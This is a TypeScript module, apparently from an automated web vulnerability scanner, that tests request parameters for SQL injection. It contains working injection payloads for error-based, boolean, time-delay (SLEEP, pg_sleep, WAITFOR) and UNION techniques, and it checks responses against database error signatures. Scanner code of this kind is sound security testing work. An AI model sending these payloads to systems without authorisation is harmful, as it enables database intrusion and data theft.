import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';
import { stats } from '../shared/utils';
import { create_logger } from '../shared/logger';

const logger = create_logger('sqli-detector');

export interface SQLiResult {
  detected: boolean;
  technique: 'error' | 'boolean' | 'time' | 'union' | 'oob' | 'none';
  dbms: string | null;
  confidence: number;
  evidence_payload: string | null;
  evidence_response: HttpResponse | null;
  notes: string[];
}

const DB_ERROR_SIGNATURES: Record<string, RegExp[]> = {
  mysql: [
    /You have an error in your SQL syntax/i,
    /Warning.*mysql_/i,
    /MySQLSyntaxErrorException/i,
    /valid MySQL result/i,
    /check the manual that corresponds to your MySQL server/i,
  ],
  mssql: [
    /Unclosed quotation mark after the character string/i,
    /Incorrect syntax near/i,
    /Microsoft OLE DB Provider for ODBC Drivers/i,
    /\[Microsoft\]\[ODBC SQL Server Driver\]/i,
  ],
  oracle: [
    /ORA-\d{5}/,
    /Oracle.*Driver/i,
    /quoted string not properly terminated/i,
  ],
  postgresql: [
    /PSQLException/i,
    /ERROR: unterminated quoted string/i,
    /syntax error at or near/i,
    /PG::SyntaxError/i,
  ],
  sqlite: [
    /SQLite3::(SQL|Query)Exception/i,
    /SQLITE_ERROR/i,
    /unrecognized token/i,
  ],
};

const ERROR_PROBES = ["'", '"', "''", "1'", '1"', "' OR '1'='1", "' OR 1=1--", "')", "')) OR 1=1--"];

const BOOLEAN_PROBES = {
  true_payload: "' OR '1'='1'-- -",
  false_payload: "' OR '1'='2'-- -",
};

const TIME_PROBES: Record<string, { payload: string; delay: number }> = {
  mysql:      { payload: "' AND SLEEP(5)-- -",                          delay: 5000 },
  postgresql: { payload: "'; SELECT pg_sleep(5)-- -",                   delay: 5000 },
  mssql:      { payload: "'; WAITFOR DELAY '0:0:5'-- -",                delay: 5000 },
  oracle:     { payload: "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -", delay: 5000 },
};

export class SQLiDetector {
  constructor(
    private coordinator: RequestCoordinator,
    private agent_id: string,
  ) {}

  async detect(
    base_request: HttpRequest,
    param_name: string,
    original_value: string,
  ): Promise<SQLiResult> {
    const notes: string[] = [];

    // STEP 1: Error-based
    for (const probe of ERROR_PROBES) {
      const payload = `${original_value}${probe}`;
      try {
        const resp = await this.send_with_param(base_request, param_name, payload);
        const dbms = this.detect_dbms_error(resp.body);
        if (dbms) {
          return {
            detected: true,
            technique: 'error',
            dbms,
            confidence: 0.95,
            evidence_payload: payload,
            evidence_response: resp,
            notes: ['Error-based SQLi 확인'],
          };
        }
      } catch (err) {
        notes.push(`error probe 실패: ${err instanceof Error ? err.message : String(err)}`);
      }
    }

    // STEP 2: Boolean-based
    try {
      const true_resp = await this.send_with_param(
        base_request,
        param_name,
        `${original_value}${BOOLEAN_PROBES.true_payload}`,
      );
      const false_resp = await this.send_with_param(
        base_request,
        param_name,
        `${original_value}${BOOLEAN_PROBES.false_payload}`,
      );
      const len_diff = Math.abs(true_resp.body.length - false_resp.body.length);
      if (len_diff >= 20 && true_resp.status === false_resp.status) {
        return {
          detected: true,
          technique: 'boolean',
          dbms: null,
          confidence: 0.85,
          evidence_payload: BOOLEAN_PROBES.true_payload,
          evidence_response: true_resp,
          notes: [...notes, `Boolean diff=${len_diff} bytes`],
        };
      }
    } catch (err) {
      notes.push(`boolean probe 실패: ${err instanceof Error ? err.message : String(err)}`);
    }

    // STEP 3: Time-based (3회 기준선 측정)
    const baseline_times: number[] = [];
    for (let i = 0; i < 3; i++) {
      try {
        const resp = await this.send_with_param(base_request, param_name, original_value);
        baseline_times.push(resp.timing_ms);
      } catch {
        baseline_times.push(0);
      }
    }
    const { avg, stddev } = stats(baseline_times);
    const threshold = avg + 3 * Math.max(stddev, 100);

    for (const [dbms, { payload, delay }] of Object.entries(TIME_PROBES)) {
      try {
        const resp = await this.send_with_param(
          base_request,
          param_name,
          `${original_value}${payload}`,
          delay + 5000,
        );
        if (resp.timing_ms > threshold && resp.timing_ms >= delay * 0.7) {
          return {
            detected: true,
            technique: 'time',
            dbms,
            confidence: 0.8,
            evidence_payload: payload,
            evidence_response: resp,
            notes: [
              ...notes,
              `baseline avg=${avg.toFixed(0)}ms stddev=${stddev.toFixed(0)}ms`,
              `actual=${resp.timing_ms}ms threshold=${threshold.toFixed(0)}ms`,
            ],
          };
        }
      } catch (err) {
        notes.push(`time probe (${dbms}) 실패: ${err instanceof Error ? err.message : String(err)}`);
      }
    }

    // STEP 4: UNION (error/boolean 성공 후에만 시도하는 것이 정석이나,
    //         independent 확인용 간단 probe 추가)
    try {
      const union = await this.send_with_param(
        base_request,
        param_name,
        `${original_value}' UNION SELECT NULL-- -`,
      );
      if (this.detect_dbms_error(union.body)) {
        return {
          detected: true,
          technique: 'union',
          dbms: null,
          confidence: 0.7,
          evidence_payload: "' UNION SELECT NULL-- -",
          evidence_response: union,
          notes: [...notes, 'UNION probe 반응'],
        };
      }
    } catch (err) {
      notes.push(`union probe 실패: ${err instanceof Error ? err.message : String(err)}`);
    }

    return {
      detected: false,
      technique: 'none',
      dbms: null,
      confidence: 0,
      evidence_payload: null,
      evidence_response: null,
      notes,
    };
  }

  private detect_dbms_error(body: string): string | null {
    for (const [dbms, patterns] of Object.entries(DB_ERROR_SIGNATURES)) {
      for (const p of patterns) {
        if (p.test(body)) return dbms;
      }
    }
    return null;
  }

  private async send_with_param(
    base: HttpRequest,
    param: string,
    value: string,
    timeout_ms?: number,
  ): Promise<HttpResponse> {
    // param이 URL 쿼리에 있으면 교체, 아니면 바디에 주입
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param)) {
        url.searchParams.set(param, value);
        return this.coordinator.execute(this.agent_id, {
          ...base,
          url: url.toString(),
          timeout_ms,
        });
      }
    } catch {
      // url 파싱 실패 시 원본 사용
    }

    // 바디 주입 (JSON 우선, form fallback)
    let new_body = base.body;
    if (new_body && new_body.trim().startsWith('{')) {
      try {
        const obj = JSON.parse(new_body) as Record<string, unknown>;
        obj[param] = value;
        new_body = JSON.stringify(obj);
      } catch {
        // ignore
      }
    } else if (new_body) {
      const parsed = new URLSearchParams(new_body);
      parsed.set(param, value);
      new_body = parsed.toString();
    } else {
      new_body = `${param}=${encodeURIComponent(value)}`;
    }

    logger.debug({ message: 'sqli probe', param, value_preview: value.slice(0, 30) });

    return this.coordinator.execute(this.agent_id, {
      ...base,
      body: new_body,
      timeout_ms,
    });
  }
}
